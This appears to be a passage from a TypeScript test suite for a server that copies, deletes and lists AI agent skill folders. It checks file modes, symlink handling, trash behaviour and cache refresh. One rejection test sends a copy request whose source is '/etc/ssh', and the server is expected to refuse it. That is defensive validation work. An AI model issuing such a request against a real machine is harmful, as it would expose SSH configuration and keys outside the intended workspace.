  assert.deepEqual([copied.body.name, copied.body.dir, copied.body.via, copied.body.files], ["deploy", dest, ["skills"], ["bin/ship.sh", "notes.md", "run.sh"]]);
  assert.equal(readFileSync(join(dest, "SKILL.md"), "utf8"), readFileSync(join(root, "skills", "deploy", "SKILL.md"), "utf8"));
  assert.deepEqual([mode(dest), mode(join(dest, "bin")), mode(join(dest, "bin", "ship.sh")), mode(join(dest, "notes.md"))], [0o755, 0o750, 0o755, 0o640], "the modes of the original, not the server's private ones");
  assert.equal(readlinkSync(join(dest, "see-also.md")), "../review/SKILL.md", "a link inside is copied as a link");
  assert.ok(existsSync(join(root, "skills", "deploy", "SKILL.md")), "the original stays");
  assert.equal((await server.api("POST", "/skills/copy", { from: join(root, "skills", "deploy"), toLevelDir: join(root, "neon") })).status, 409);
  // reached through the linked skills folder, into a level's explicit folder
  const viaLink = await server.api("POST", "/skills/copy", { from: join(root, ".claude", "skills", "review"), toLevelDir: join(root, "ramen"), via: ".agents/skills" });
  assert.deepEqual([viaLink.status, viaLink.body.dir], [201, join(root, "ramen", ".agents", "skills", "review")]);
  for (const [status, body] of [
    [400, { from: join(root, "skills"), toLevelDir: join(root, "neon") }],
    [400, { from: join(root, "skills", "deploy", "notes.md"), toLevelDir: join(root, "neon") }],
    [400, { from: join(root, "kb"), toLevelDir: join(root, "neon") }],
    [404, { from: join(root, "skills", "ghost"), toLevelDir: join(root, "neon") }],
    [400, { from: join(root, "skills", "deploy"), toLevelDir: "/tmp" }],
    [400, { from: "/etc/ssh", toLevelDir: join(root, "neon") }],
    [400, { from: join(root, "skills", "deploy"), toLevelDir: join(root, "skills", "deploy") }], // into itself
  ] as const) assert.equal((await server.api("POST", "/skills/copy", body)).status, status, JSON.stringify(body));

  // delete: the whole folder, kept in the trash
  const del = (dir: string) => server.api("DELETE", `/skills?dir=${q(dir)}`);
  assert.equal((await del(dest)).status, 204);
  assert.equal(existsSync(dest), false);
  assert.equal(readFileSync(join(trashed(dest), "bin", "ship.sh"), "utf8"), "#!/bin/sh\n");
  assert.equal((await del(dest)).status, 404);
  // a skill that is a link (the root's review skill linked into ramen): only the link goes
  symlinkSync("../../skills/review", join(root, "ramen", "skills", "shared-review"));
  assert.equal((await del(join(root, "ramen", "skills", "shared-review"))).status, 204);
  assert.ok(existsSync(join(root, "skills", "review", "SKILL.md")));
  assert.ok(lstatSync(trashed(join(root, "ramen", "skills", "shared-review"))).isSymbolicLink());
  // a global skill
  assert.equal((await del(join(home, ".claude", "skills", "global-helper"))).status, 204);
  assert.deepEqual((await detail(root)).levels.find((l) => l.cli === "claude")!.skills, []);
  // not skill folders
  for (const dir of [join(root, "skills"), join(root, "skills", "deploy", "bin"), join(home, ".claude", "skills"), join(root, "neon"), join(root, "kb")]) assert.equal((await del(dir)).status, 400, dir);
  assert.equal((await server.api("DELETE", "/skills")).status, 400);
  rmSync(join(root, "skills", "deploy", "bin"), { recursive: true });
  rmSync(join(root, "skills", "deploy", "see-also.md"));
});

test("with the listing remembered for a few seconds, what TDZ itself changes still shows at once", async () => {
  const cached = await startTestServer({ host: createFakeHosts().api, scanCacheMs: 60_000 });
  try {
    const other = buildExampleHome(cached.home);
    const rootId = (await cached.api("POST", "/agent-roots", { path: other })).body.id;
    const names = async () => (await cached.api("GET", "/agents")).body.agents.map((a: { relPath: string; skillCount: number }) => `${a.relPath}:${a.skillCount}`);
    assert.deepEqual(await names(), [":2", "neon:1", "ramen:0", "team/sake:0"]);
    file(join(other, "behind", "AGENTS.md")); // behind the server's back: not seen yet
    assert.deepEqual(await names(), [":2", "neon:1", "ramen:0", "team/sake:0"]);
    await cached.api("POST", "/skills", { levelDir: join(other, "ramen"), name: "broth" });
    assert.deepEqual(await names(), [":2", "behind:0", "neon:1", "ramen:1", "team/sake:0"]);
    await cached.api("PUT", "/files", { path: join(other, "scratch", "AGENTS.md"), content: "# scratch\n" });
    assert.ok((await names()).includes("scratch:0"));
    await cached.api("DELETE", `/files?path=${q(join(other, "scratch", "AGENTS.md"))}`);
    assert.equal((await names()).includes("scratch:0"), false);
    await cached.api("POST", "/agents", { rootId, relPath: "fresh" });
    assert.ok((await names()).includes("fresh:0"));
  } finally {
    await cached.destroy();
  }
});
